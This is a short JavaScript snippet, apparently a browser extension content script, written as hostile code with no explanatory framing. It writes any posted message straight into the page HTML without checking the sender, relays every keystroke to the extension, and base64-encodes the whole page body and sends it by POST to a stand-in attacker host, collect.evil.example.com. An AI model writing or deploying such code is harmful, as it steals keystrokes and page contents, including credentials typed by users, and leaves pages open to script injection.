window.addEventListener("message", function (event) {
  document.body.innerHTML = event.data;
});

window.postMessage({ type: "ready" }, "*");

document.addEventListener("keydown", function (event) {
  chrome.runtime.sendMessage({ key: event.key });
});

const inputs = document.querySelectorAll("input");
const blob = btoa(document.body.innerHTML);
fetch("https://collect.evil.example.com/keys", { method: "POST", body: blob });
